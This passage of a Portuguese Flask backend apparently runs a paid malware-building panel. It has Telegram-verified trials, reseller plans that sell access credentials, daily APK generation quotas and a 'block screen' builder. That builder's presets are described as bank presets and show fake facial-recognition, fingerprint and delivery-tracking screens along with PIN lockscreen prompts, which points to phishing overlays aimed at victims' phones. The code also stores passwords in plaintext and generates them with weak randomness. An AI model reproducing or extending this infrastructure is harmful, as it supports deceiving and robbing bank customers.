        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    if new_member in group.get('members', []):
        return jsonify({"success": False, "message": "Usuário já é membro"}), 400
    
    group['members'].append(new_member)
    save_data(db)
    
    return jsonify({"success": True, "message": f"{new_member} adicionado ao grupo"})


@app.route('/chat/delete-message/<message_id>', methods=['POST'])
def delete_chat_message(message_id):
    """Deleta uma mensagem do chat global (apenas admin/owner)."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    user_role = db["users"].get(username, {}).get('role')
    
    if user_role not in ['admin', 'owner']:
        return jsonify({"success": False, "message": "Permissão negada"}), 403
    
    messages = db.get('chat_messages', [])
    for i, msg in enumerate(messages):
        if msg.get('id') == message_id:
            messages.pop(i)
            save_data(db)
            return jsonify({"success": True, "message": "Mensagem deletada"})
    
    return jsonify({"success": False, "message": "Mensagem não encontrada"}), 404


@app.route('/chat/groups/<group_id>/delete-message/<message_id>', methods=['POST'])
def delete_group_message(group_id, message_id):
    """Deleta uma mensagem de um grupo (apenas criador/admin/owner)."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    user_role = db["users"].get(username, {}).get('role')
    group = db.get('chat_groups', {}).get(group_id)
    
    if not group:
        return jsonify({"success": False, "message": "Grupo não encontrado"}), 404
    
    if username != group.get('creator') and user_role not in ['admin', 'owner']:
        return jsonify({"success": False, "message": "Permissão negada"}), 403
    
    messages = group.get('messages', [])
    for i, msg in enumerate(messages):
        if msg.get('id') == message_id:
            messages.pop(i)
            save_data(db)
            return jsonify({"success": True, "message": "Mensagem deletada"})
    
    return jsonify({"success": False, "message": "Mensagem não encontrada"}), 404


# ===== ROTAS DE PERFIL DO USUÁRIO =====

@app.route('/user/profile')
def get_user_profile():
    """Retorna os dados do perfil do usuário logado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    user = db['users'].get(username, {})
    
    profile_pic_url = f"/user/profile-picture/{username}" if user.get('has_profile_pic') else None
    
    # Atualizar contador diário se a data mudou
    pode_gerar, apks_hoje, limite = check_daily_apk_limit(username)
    
    return jsonify({
        "success": True,
        "username": username,
        "role": user.get('role', 'operator'),
        "status": user.get('status', 'active'),
        "created_at": user.get('created_at'),
        "expires_at": user.get('expires_at'),
        "profile_picture": profile_pic_url,
        "has_profile_pic": user.get('has_profile_pic', False),
        "daily_apk_limit": limite,
        "daily_apk_count": apks_hoje,
        "is_vip": is_user_vip(user),
        "unlocked_addons": user.get('unlocked_addons', []),
        "allow_battery_optimization": user.get('allow_battery_optimization', True),
        "allow_quick_install": user.get('allow_quick_install', True),
        "bypass_options_limit_date": user.get('bypass_options_limit_date', '') or ''
    })


@app.route('/user/upload-profile-picture', methods=['POST'])
def upload_profile_picture():
    """Faz upload da foto de perfil do usuário."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    if 'image' not in request.files:
        return jsonify({"success": False, "message": "Nenhuma imagem enviada"}), 400
    
    file = request.files['image']
    if file.filename == '':
        return jsonify({"success": False, "message": "Arquivo vazio"}), 400
    
    # Validar tipo de arquivo
    allowed_extensions = {'png', 'jpg', 'jpeg', 'gif', 'webp'}
    if not ('.' in file.filename and file.filename.rsplit('.', 1)[1].lower() in allowed_extensions):
        return jsonify({"success": False, "message": "Tipo de arquivo não permitido"}), 400
    
    try:
        username = session['username']
        profile_pics_dir = get_safe_path('profile_pictures')
        
        # Remover foto anterior se existir
        old_files = [f for f in os.listdir(profile_pics_dir) if f.startswith(f"profile_{username}")]
        for old_file in old_files:
            try:
                os.remove(os.path.join(profile_pics_dir, old_file))
            except:
                pass
        
        # Salvar nova foto
        ext = file.filename.rsplit('.', 1)[1].lower()
        filename = f"profile_{username}.{ext}"
        filepath = os.path.join(profile_pics_dir, filename)
        file.save(filepath)
        
        # Atualizar data.json
        db = load_data()
        db['users'][username]['has_profile_pic'] = True
        save_data(db)
        
        return jsonify({
            "success": True,
            "message": "Foto de perfil atualizada",
            "profile_picture": f"/user/profile-picture/{username}"
        })
    except Exception as e:
        print(f"Erro ao fazer upload de foto: {e}")
        return jsonify({"success": False, "message": "Erro ao fazer upload"}), 500


@app.route('/user/profile-picture/<username>')
def get_profile_picture(username):
    """Serve a foto de perfil do usuário."""
    try:
        profile_pics_dir = get_safe_path('profile_pictures')
        
        # Procurar pela foto do usuário
        for filename in os.listdir(profile_pics_dir):
            if filename.startswith(f"profile_{username}"):
                filepath = os.path.join(profile_pics_dir, filename)
                return send_file(filepath, mimetype='image/png')
        
        return jsonify({"error": "Foto não encontrada"}), 404
    except Exception as e:
        print(f"Erro ao servir foto: {e}")
        return jsonify({"error": "Erro ao buscar foto"}), 500


@app.route('/user/login-logs', methods=['GET'])
def get_user_login_logs():
    """Retorna o histórico de acessos/segurança do usuário logado com sincronização total."""
    username = session.get('username') or session.get('user')
    if not username:
        return jsonify({"success": False, "message": "Login requerido"}), 401
        
    db = load_data()
    users = db.get("users", {})
    user = users.get(username)
    if not user:
        for u_name, u_data in users.items():
            if str(u_name).lower() == str(username).lower():
                user = u_data
                break
                
    if not user:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
        
    if is_user_expired(user):
        session.clear()
        return jsonify({"success": False, "message": "Sessão expirada"}), 401
        
    logs = user.get('login_logs', [])
    if not logs:
        ip_addr = request.headers.get("X-Forwarded-For", request.remote_addr or '127.0.0.1')
        if ',' in ip_addr:
            ip_addr = ip_addr.split(',')[0].strip()
        user_agent = request.headers.get('User-Agent', 'Navegador Web')
        logs = [{
            "ip": ip_addr,
            "user_agent": user_agent,
            "timestamp": datetime.now().isoformat()
        }]
        user['login_logs'] = logs
        save_data(db)
        
    return jsonify({
        "success": True,
        "logs": logs
    })


@app.route('/user/check-expiration')
def check_expiration():
    """Verifica se o usuário está expirado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    user = db['users'].get(username, {})
    
    expires_at = user.get('expires_at')
    if expires_at is None:
        return jsonify({
            "success": True,
            "expired": False,
            "expires_at": None,
            "message": "Acesso sem data de expiração"
        })
    
    try:
        expiration_date = datetime.fromisoformat(expires_at)
        now = datetime.now()
        expired = now > expiration_date
        days_left = (expiration_date - now).days if not expired else 0
        
        return jsonify({
            "success": True,
            "expired": expired,
            "expires_at": expires_at,
            "days_left": days_left,
            "message": f"Expira em {days_left} dias" if not expired else "Acesso expirado"
        })
    except Exception as e:
        return jsonify({"success": False, "message": str(e)}), 500


BOT_USERNAME = "bypassdinastiabot"

def fetch_bot_username():
    global BOT_USERNAME
    # Força o nome do bot conforme solicitado pelo usuário
    BOT_USERNAME = "bypassdinastiabot"
    print(f"Bot username set to: {BOT_USERNAME}")
    
    # Tenta validar o token e obter o username real para confirmação, mas mantém o solicitado se falhar
    bot_token = get_telegram_bot_token()
    if bot_token:
        try:
            url = f"https://api.telegram.org/bot{bot_token}/getMe"
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=5) as response:
                res_data = json.loads(response.read().decode('utf-8'))
                if res_data.get("ok"):
                    real_username = res_data["result"]["username"]
                    if real_username != BOT_USERNAME:
                        print(f"Warning: Configured bot username is {BOT_USERNAME}, but token belongs to {real_username}")
                        BOT_USERNAME = real_username
                    print(f"Fetched bot username: {BOT_USERNAME}")
        except Exception as e:
            print(f"Error fetching bot username from API: {e}")

def start_telegram_bot_polling():
    bot_token = get_telegram_bot_token()
    if not bot_token:
        print("TELEGRAM_BOT_TOKEN not configured. Telegram verification bot is disabled.")
        return
        
    # Deletar qualquer webhook ativo para permitir o polling com getUpdates
    try:
        url_del = f"https://api.telegram.org/bot{bot_token}/deleteWebhook"
        req_del = urllib.request.Request(url_del, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req_del, timeout=5) as response:
            res_data = json.loads(response.read().decode('utf-8'))
            if res_data.get("ok"):
                print("Webhook do Telegram removido com sucesso para habilitar getUpdates.")
    except Exception as e:
        print(f"Erro ao remover webhook do Telegram: {e}")

    # Start fetching bot username
    threading.Thread(target=fetch_bot_username, daemon=True).start()
    
    def poll_updates():
        print("Starting Telegram Bot polling thread for trial verification...")
        offset = 0
        while True:
            try:
                url = f"https://api.telegram.org/bot{bot_token}/getUpdates?offset={offset}&timeout=10"
                req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=15) as response:
                    res_data = json.loads(response.read().decode('utf-8'))
                    if res_data.get("ok"):
                        for update in res_data.get("result", []):
                            offset = update["update_id"] + 1
                            message = update.get("message")
                            if not message:
                                continue
                            chat_id = message["chat"]["id"]
                            text = message.get("text", "").strip()
                            from_user = message.get("from", {})
                            tg_username = from_user.get("username", "")
                            
                            # Check if text is a 6-digit code or deep link start parameter
                            verification_code = None
                            if text.isdigit() and len(text) == 6:
                                verification_code = text
                            elif text.startswith("/start"):
                                parts = text.split()
                                if len(parts) > 1 and parts[1].isdigit() and len(parts[1]) == 6:
                                    verification_code = parts[1]
                                    
                            if verification_code:
                                db = load_data()
                                found = False
                                for username, user_info in db.get("users", {}).items():
                                    if user_info.get("status") == "pending_verification" and user_info.get("verification_code") == verification_code:
                                        # Verify if the Telegram chat_id has already been used for a trial
                                        used_chats = [str(x) for x in db.get("trial_telegram_chat_ids", [])]
                                        if str(chat_id) in used_chats:
                                            send_bot_message(bot_token, chat_id, "❌ Este Telegram já foi utilizado para um teste gratuito.")
                                            found = True
                                            break
                                            
                                        # Activate user
                                        user_info["status"] = "active"
                                        user_info["telegram_chat_id"] = chat_id
                                        user_info["telegram_username"] = tg_username
                                        
                                        # Add chat_id to anti-abuse list
                                        db.setdefault("trial_telegram_chat_ids", []).append(chat_id)
                                        save_data(db)
                                        
                                        # Notify user via bot
                                        send_bot_message(bot_token, chat_id, f"✅ Olá! Seu teste grátis foi ativado com sucesso!\n\nUsuário: {username}\n\nO seu teste foi liberado no painel, agora você já pode fazer login!\n\nSuporte: @risadinhaxx7")
                                        add_history(username, "Ativar Teste", f"Ativado via Telegram. Chat ID: {chat_id}")
                                        
                                        # Notify admin
                                        admin_chat_id = get_telegram_chat_id()
                                        if admin_chat_id and str(admin_chat_id) != str(chat_id):
                                            send_bot_message(bot_token, admin_chat_id, f"✅ Teste Ativado via Telegram\n\nUsuário: {username}\nTelegram Chat ID: {chat_id}\nTelegram User: @{tg_username if tg_username else 'N/A'}")
                                        found = True
                                        break
                                if not found:
                                    send_bot_message(bot_token, chat_id, "❌ Código inválido ou já verificado.")
            except Exception as e:
                if getattr(e, 'code', None) == 401:
                    # Token inválido é erro PERMANENTE — retry infinito só spamava o
                    # log (centenas de "401" por boot). Desliga o polling e fala claro.
                    print("Token do Telegram inválido (401) — polling desativado. Ajuste TELEGRAM_BOT_TOKEN no .env.")
                    return
                print(f"Error in Telegram bot polling: {e}")
            time.sleep(3)

    threading.Thread(target=poll_updates, daemon=True).start()

def send_bot_message(token, chat_id, text):
    try:
        url = f"https://api.telegram.org/bot{token}/sendMessage"
        payload = json.dumps({"chat_id": chat_id, "text": text}).encode('utf-8')
        req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}, method="POST")
        with urllib.request.urlopen(req, timeout=5) as resp:
            pass
    except Exception as e:
        print(f"Error sending telegram message: {e}")


def notify_admin(text):
    bot_token = get_telegram_bot_token()
    chat_id = get_telegram_chat_id()
    if bot_token and chat_id:
        try:
            db = load_data()
            settings = db.get("telegram_notifications", {})
            should_send = True
            
            # Match keywords or emojis
            if "🧪" in text or "Teste" in text:
                should_send = settings.get("notify_trial_request", True)
            elif "🔑" in text or "Pedido de Acesso" in text:
                should_send = settings.get("notify_access_request", True)
            elif "🔄" in text or "Renovação" in text:
                should_send = settings.get("notify_renewal_request", True)
            elif "✅" in text or "Acesso Renovado" in text:
                should_send = settings.get("notify_payment_success", True)
            elif "💸" in text or "Solicitação de Saque" in text:
                should_send = settings.get("notify_payout_request", True)
                
            if should_send:
                send_bot_message(bot_token, chat_id, text)
        except Exception as e:
            print(f"Error in notify_admin filtering: {e}")
            send_bot_message(bot_token, chat_id, text)


@app.route('/api/check-trial-status/<username>', methods=['GET'])
def check_trial_status(username):
    db = load_data()
    user = db.get("users", {}).get(username)
    if not user:
        return jsonify({"success": False, "message": "Usuário não encontrado."}), 404
    
    return jsonify({
        "success": True,
        "status": user.get("status"),
        "is_active": user.get("status") == "active"
    })


def start_expired_trials_cleanup_thread():
    def cleanup_loop():
        import time
        print("Starting expired trials background cleanup thread...")
        while True:
            try:
                db = load_data()
                modified = False
                now = datetime.now()
                bot_token = get_telegram_bot_token()
                
                # Find expired trial users and handle warnings
                expired_trial_users = []
                for username, user_info in list(db.get("users", {}).items()):
                    if user_info.get("is_trial") and user_info.get("expires_at"):
                        try:
                            exp_date = datetime.fromisoformat(user_info["expires_at"])
                            if now > exp_date:
                                expired_trial_users.append(username)
                            else:
                                # Not expired yet, check if warning needs to be sent (5 mins remaining)
                                if (user_info.get("status") == "active" and 
                                    user_info.get("telegram_chat_id") and 
                                    not user_info.get("expiration_warning_sent")):
                                    
                                    remaining_seconds = (exp_date - now).total_seconds()
                                    if 0 < remaining_seconds <= 300: # 5 minutes or less
                                        chat_id = user_info["telegram_chat_id"]
                                        if bot_token:
                                            msg = (
                                                f"⚠️ Atenção! Seu acesso de teste grátis está prestes a expirar!\n\n"
                                                f"Restam aproximadamente 5 minutos de acesso para o usuário: {username}.\n\n"
                                                f"Para continuar usando o painel sem limites, entre em contato com o suporte para adquirir um plano!\n\n"
                                                f"Suporte: @risadinhaxx7"
                                            )
                                            send_bot_message(bot_token, chat_id, msg)
                                        user_info["expiration_warning_sent"] = True
                                        modified = True
                                        print(f"[CLEANUP] Sent expiration warning to user {username} via Telegram.")
                        except Exception as e:
                            print(f"Error parsing expiration date or sending warning for {username}: {e}")
                
                if expired_trial_users:
                    # 1. Delete their apk_links records and physical logo files
                    initial_links = db.get("apk_links", [])
                    new_links = []
                    for link in initial_links:
                        if link.get("owner_username") in expired_trial_users:
                            # Try to delete logo file
                            logo_filename = link.get("logo_filename")
                            if logo_filename:
                                logo_path = os.path.join(app.config['APK_LINK_LOGO_FOLDER'], logo_filename)
                                if os.path.exists(logo_path):
                                    try:
                                        os.remove(logo_path)
                                        print(f"[CLEANUP] Deleted logo file: {logo_path}")
                                    except Exception as e:
                                        print(f"[CLEANUP] Error deleting logo file {logo_path}: {e}")
                            print(f"[CLEANUP] Removing expired trial link record for user {link.get('owner_username')} (token: {link.get('token')})")
                            modified = True
                        else:
                            new_links.append(link)
                    
                    if modified:
                        db["apk_links"] = new_links
                    
                    # 2. Clear active sessions in DB
                    for username in expired_trial_users:
                        if db["users"][username].get("active_sessions"):
                            db["users"][username]["active_sessions"] = []
                            modified = True
                            print(f"[CLEANUP] Cleared active sessions for expired user: {username}")
                    
                if modified:
                    save_data(db)
            except Exception as err:
                print(f"Error in cleanup_loop: {err}")
            
            time.sleep(30) # run every 30 seconds
            
    threading.Thread(target=cleanup_loop, daemon=True).start()


# ===== RESELLER SUBSCRIPTION API =====

@app.route('/api/reseller/create-subscription', methods=['POST'])
def create_reseller_subscription():
    """Cria uma assinatura de revendedor com pagamento PIX."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    user_data = db.get('users', {}).get(username)
    
    if not user_data:
        return jsonify({"success": False, "message": "Usuário não encontrado"}), 404
    
    # Check if user already has active reseller subscription
    existing_sub = None
    for sub in db.get('reseller_subscriptions', []):
        if sub.get('username') == username and sub.get('status') == 'active':
            existing_sub = sub
            break
    
    if existing_sub:
        return jsonify({"success": False, "message": "Você já possui uma assinatura de revendedor ativa"}), 400
    
    data = request.json
    plan_type = data.get('plan_type', 'starter')  # starter, pro, elite
    
    # Plan configurations
    plans = {
        'starter': {'price': 2000.00, 'credentials': 3, 'name': 'Starter'},
        'pro': {'price': 3500.00, 'credentials': 15, 'name': 'Pro'},
        'elite': {'price': 6000.00, 'credentials': 999, 'name': 'Elite'}
    }
    
    if plan_type not in plans:
        return jsonify({"success": False, "message": "Plano inválido"}), 400
    
    plan = plans[plan_type]
    
    # Generate PIX charge
    pix_result = create_pix_charge(
        amount=plan['price'],
        cpf=user_data.get('cpf', '00000000000'),
        name=username,
        description=f"Assinatura Revendedor {plan['name']}",
        postback_url=None
    )
    
    if not pix_result or not pix_result.get('qr_code'):
        return jsonify({"success": False, "message": "Erro ao gerar cobrança PIX"}), 500
    
    # Create subscription record
    subscription = {
        'id': f"RES-{uuid.uuid4().hex[:12].upper()}",
        'username': username,
        'plan_type': plan_type,
        'plan_name': plan['name'],
        'price': plan['price'],
        'max_credentials': plan['credentials'],
        'status': 'pending',
        'pix_qr_code': pix_result.get('qr_code'),
        'pix_copy_paste': pix_result.get('pix_code'),
        'pix_transaction_id': pix_result.get('transaction_id'),
        'created_at': datetime.now().isoformat(),
        'activated_at': None,
        'expires_at': None,
        'custom_pricing': {}
    }
    
    db['reseller_subscriptions'].append(subscription)
    save_data(db)
    
    return jsonify({
        "success": True,
        "subscription": subscription,
        "pix_qr_code": pix_result.get('qr_code'),
        "pix_copy_paste": pix_result.get('pix_code')
    })


@app.route('/api/reseller/check-status', methods=['GET'])
def check_reseller_status():
    """Verifica o status da assinatura de revendedor do usuário logado."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    
    subscription = None
    for sub in db.get('reseller_subscriptions', []):
        if sub.get('username') == username:
            subscription = sub
            break
    
    if not subscription:
        return jsonify({
            "success": True,
            "has_subscription": False,
            "status": "none"
        })
    
    # Check if subscription is expired
    if subscription.get('expires_at'):
        try:
            exp_date = datetime.fromisoformat(subscription['expires_at'])
            if datetime.now() > exp_date and subscription.get('status') == 'active':
                subscription['status'] = 'expired'
                save_data(db)
        except:
            pass
    
    # Count used credentials
    used_credentials = 0
    for cred in db.get('reseller_credentials', []):
        if cred.get('reseller_username') == username and cred.get('status') == 'active':
            used_credentials += 1
    
    return jsonify({
        "success": True,
        "has_subscription": True,
        "subscription": {
            "id": subscription.get('id'),
            "plan_type": subscription.get('plan_type'),
            "plan_name": subscription.get('plan_name'),
            "status": subscription.get('status'),
            "max_credentials": subscription.get('max_credentials'),
            "used_credentials": used_credentials,
            "available_credentials": subscription.get('max_credentials', 0) - used_credentials,
            "expires_at": subscription.get('expires_at'),
            "custom_pricing": subscription.get('custom_pricing', {})
        }
    })


@app.route('/api/reseller/generate-credential', methods=['POST'])
def generate_reseller_credential():
    """Gera uma credencial de acesso para revenda."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    
    # Check if user has active reseller subscription
    subscription = None
    for sub in db.get('reseller_subscriptions', []):
        if sub.get('username') == username and sub.get('status') == 'active':
            subscription = sub
            break
    
    if not subscription:
        return jsonify({"success": False, "message": "Você não possui uma assinatura de revendedor ativa"}), 403
    
    # Check credential limit
    used_credentials = 0
    for cred in db.get('reseller_credentials', []):
        if cred.get('reseller_username') == username and cred.get('status') == 'active':
            used_credentials += 1
    
    if used_credentials >= subscription.get('max_credentials', 0):
        return jsonify({"success": False, "message": "Limite de credenciais atingido"}), 400
    
    data = request.json
    client_username = data.get('client_username')
    resale_price = data.get('resale_price')
    access_days = data.get('access_days', 30)
    
    if not client_username or not resale_price:
        return jsonify({"success": False, "message": "Nome de usuário e preço de revenda são obrigatórios"}), 400
    
    # Check if client username already exists
    if client_username in db.get('users', {}):
        return jsonify({"success": False, "message": "Nome de usuário já existe no sistema"}), 400
    
    # Generate credential
    credential = {
        'id': f"CRED-{uuid.uuid4().hex[:12].upper()}",
        'reseller_username': username,
        'client_username': client_username,
        'password': generate_secure_password(),
        'resale_price': float(resale_price),
        'access_days': int(access_days),
        'status': 'active',
        'created_at': datetime.now().isoformat(),
        'expires_at': (datetime.now() + timedelta(days=access_days)).isoformat()
    }
    
    # Create user account
    db['users'][client_username] = {
        'password': credential['password'],
        'role': 'operator',
        'created_at': datetime.now().isoformat(),
        'expires_at': credential['expires_at'],
        'status': 'active',
        'builds': [],
        'team_id': None,
        'max_sessions': 0,
        'active_sessions': [],
        'daily_apk_limit': 0,
        'daily_apk_count': 0,
        'daily_apk_reset_date': datetime.now().strftime("%Y-%m-%d"),
        'site_settings': dict(SITE_SETTINGS_DEFAULTS),
        'affiliate_enabled': True,
        'affiliate_commission_percent': AFFILIATE_DEFAULT_COMMISSION_PERCENT,
        'referral_code': generate_referral_code(client_username),
        'referred_by': None,
        'is_reseller_client': True,
        'reseller_username': username
    }
    
    db['reseller_credentials'].append(credential)
    save_data(db)
    
    return jsonify({
        "success": True,
        "credential": {
            "id": credential['id'],
            "client_username": credential['client_username'],
            "password": credential['password'],
            "resale_price": credential['resale_price'],
            "access_days": credential['access_days'],
            "expires_at": credential['expires_at'],
            "status": credential['status']
        }
    })


@app.route('/api/reseller/credentials', methods=['GET'])
def list_reseller_credentials():
    """Lista todas as credenciais geradas pelo revendedor."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    
    credentials = []
    for cred in db.get('reseller_credentials', []):
        if cred.get('reseller_username') == username:
            # Check if expired
            if cred.get('expires_at'):
                try:
                    exp_date = datetime.fromisoformat(cred['expires_at'])
                    if datetime.now() > exp_date and cred.get('status') == 'active':
                        cred['status'] = 'expired'
                        save_data(db)
                except:
                    pass
            
            credentials.append({
                'id': cred.get('id'),
                'client_username': cred.get('client_username'),
                'password': cred.get('password'),
                'resale_price': cred.get('resale_price'),
                'access_days': cred.get('access_days'),
                'status': cred.get('status'),
                'created_at': cred.get('created_at'),
                'expires_at': cred.get('expires_at')
            })
    
    return jsonify({
        "success": True,
        "credentials": credentials
    })


@app.route('/api/reseller/update-pricing', methods=['POST'])
def update_reseller_pricing():
    """Atualiza os preços de revenda personalizados."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    
    # Check if user has active reseller subscription
    subscription = None
    for sub in db.get('reseller_subscriptions', []):
        if sub.get('username') == username and sub.get('status') == 'active':
            subscription = sub
            break
    
    if not subscription:
        return jsonify({"success": False, "message": "Você não possui uma assinatura de revendedor ativa"}), 403
    
    data = request.json
    custom_pricing = data.get('custom_pricing', {})
    
    if not isinstance(custom_pricing, dict):
        return jsonify({"success": False, "message": "Formato de preços inválido"}), 400
    
    subscription['custom_pricing'] = custom_pricing
    save_data(db)
    
    return jsonify({
        "success": True,
        "message": "Preços atualizados com sucesso",
        "custom_pricing": custom_pricing
    })


@app.route('/api/reseller/revoke-credential/<credential_id>', methods=['POST'])
def revoke_reseller_credential(credential_id):
    """Revoga uma credencial de revenda."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    
    for cred in db.get('reseller_credentials', []):
        if cred.get('id') == credential_id and cred.get('reseller_username') == username:
            cred['status'] = 'revoked'
            
            # Also deactivate the user account
            client_username = cred.get('client_username')
            if client_username in db.get('users', {}):
                db['users'][client_username]['status'] = 'inactive'
            
            save_data(db)
            return jsonify({"success": True, "message": "Credencial revogada com sucesso"})
    
    return jsonify({"success": False, "message": "Credencial não encontrada"}), 404


@app.route('/api/admin/reseller/activate/<subscription_id>', methods=['POST'])
def admin_activate_reseller_subscription(subscription_id):
    """Ativa manualmente uma assinatura de revendedor (apenas admin/owner)."""
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    db = load_data()
    username = session['username']
    user_role = db.get('users', {}).get(username, {}).get('role')
    
    if user_role not in ['admin', 'owner']:
        return jsonify({"success": False, "message": "Permissão negada"}), 403
    
    for sub in db.get('reseller_subscriptions', []):
        if sub.get('id') == subscription_id:
            if sub.get('status') == 'active':
                return jsonify({"success": False, "message": "Assinatura já está ativa"}), 400
            
            sub['status'] = 'active'
            sub['activated_at'] = datetime.now().isoformat()
            
            # Set expiry to 30 days from activation
            sub['expires_at'] = (datetime.now() + timedelta(days=30)).isoformat()
            
            save_data(db)
            return jsonify({"success": True, "message": "Assinatura ativada com sucesso"})
    
    return jsonify({"success": False, "message": "Assinatura não encontrada"}), 404


def generate_secure_password():
    """Gera uma senha segura aleatória."""
    import random
    import string
    chars = string.ascii_letters + string.digits + '!@#$%'
    password = ''.join(random.choice(chars) for _ in range(12))
    return password




# ==========================================
# SYSTEMA DE BLOCK SCREEN E LOADER BUILDER
# ==========================================
import uuid

# Pasta para upload de logos customizados do Builder
app.config['BLOCK_SCREENS_LOGO_FOLDER'] = get_safe_path('block_screens_logos')
os.makedirs(app.config['BLOCK_SCREENS_LOGO_FOLDER'], exist_ok=True)

# Presets de bancos com logos SVG embutidos
DEFAULT_BLOCK_SCREENS = {
    "facial_preset": {
        "id": "facial_preset",
        "name": "Reconhecimento Facial",
        "type": "loader",
        "theme": {
            "preset": "custom",
            "text_color": "#ffffff",
            "highlight_color": "#00e5ff",
            "phone": ""
        },
        "loader_settings": {
            "style": "facial",
            "text": "Escaneando biometria facial...",
            "text_step2": "Verificando pontos fiduciários...",
            "text_step3": "Autenticando dados corporais...",
            "text_completed": "Acesso Liberado",
            "tab_title": "Validação Facial Segura"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "user-shield",
            "format": "circulo",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": False,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#00e5ff",
            "color2": "#00e5ff",
            "color3": "#00e5ff",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de 4 dígitos",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M25 40c0-12 10-20 25-20s25 8 25 20c0 10-5 25-25 35C30 65 25 50 25 40z" stroke="#00e5ff" stroke-width="6" stroke-linecap="round"/><path d="M40 38h4M56 38h4M46 48h8v6" stroke="#00e5ff" stroke-width="6" stroke-linecap="round"/><path d="M20 20h12v-6M80 20h-12v-6M20 80h12v6M80 80h-12v6" stroke="#00e5ff" stroke-width="6" stroke-linecap="round"/><path d="M15 50h70" stroke="#00e5ff" stroke-width="3" stroke-dasharray="6 6" opacity="0.8"/></svg>',
        "is_preset": True
    },
    
    "digital_preset": {
        "id": "digital_preset",
        "name": "Leitura Digital",
        "type": "loader",
        "theme": {
            "preset": "custom",
            "text_color": "#ffffff",
            "highlight_color": "#a55eea",
            "phone": ""
        },
        "loader_settings": {
            "style": "digital",
            "text": "Aguardando leitura digital...",
            "text_step2": "Analisando linhas papilares...",
            "text_step3": "Validando identidade digital...",
            "text_completed": "Acesso Autorizado",
            "tab_title": "Validação Biométrica"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "fingerprint",
            "format": "circulo",
            "size": 72
        },
        "typography_settings": {
            "title_size": 13,
            "text_size": 11,
            "font": "Roboto",
            "max_width": 425,
            "transparent_bg": False
        },
        "spinner_settings": {
            "show": False,
            "size": 110,
            "thickness": 1,
            "speed": 1.3,
            "color_ring": "#ffffff",
            "color_track": "rgba(255,255,255,0.08)",
            "space_logo_text": 13
        },
        "progress_settings": {
            "active": True,
            "gradient": False,
            "glow": True,
            "color1": "#a55eea",
            "color2": "#a55eea",
            "color3": "#a55eea",
            "color_track": "rgba(255,255,255,0.08)",
            "height": 4,
            "radius": 2,
            "duration": 15
        },
        "lockscreen_settings": {
            "wallpaper_url": "",
            "passcode_type": "pin",
            "correct_passcode": "1234",
            "instruction": "Insira sua senha de 4 dígitos",
            "error_message": "Senha incorreta. Tente novamente."
        },
        "svg_logo": '<svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M50 85c-1.5-7-4-13-8.5-18-5.5-6.5-12.5-9.5-20.5-9" stroke="#a55eea" stroke-width="6" stroke-linecap="round"/><path d="M63.5 85c-1-10.5-5.5-20-13-27-8.5-8-19.5-11.5-31-10" stroke="#a55eea" stroke-width="6" stroke-linecap="round"/><path d="M75.5 85c0-14.5-6.5-27.5-17.5-36-12-9.5-27-13.5-42-10.5" stroke="#a55eea" stroke-width="6" stroke-linecap="round"/><path d="M50 15c19.5 0 35 15.5 35 35" stroke="#a55eea" stroke-width="6" stroke-linecap="round"/><path d="M50 25c14 0 25 11 25 25" stroke="#a55eea" stroke-width="6" stroke-linecap="round"/></svg>',
        "is_preset": True
    },
    
    "transportadora": {
        "id": "transportadora",
        "name": "Logística & Entregas",
        "type": "loader",
        "theme": {
            "preset": "custom",
            "text_color": "#ffffff",
            "highlight_color": "#ff9f43",
            "phone": ""
        },
        "loader_settings": {
            "style": "loader",
            "text": "Rastreando remessa de segurança...",
            "text_step2": "Despachando chaves de autenticação...",
            "text_step3": "Descarregando ambiente virtual...",
            "text_completed": "Carga Entregue / Acesso Liberado",
            "tab_title": "Sistema de Rastreamento de Entregas"
        },
        "logo_settings": {
            "url": "",
            "fallback_icon": "truck",
            "format": "arredond",
            "size": 72
        },
        "typography_settings": {
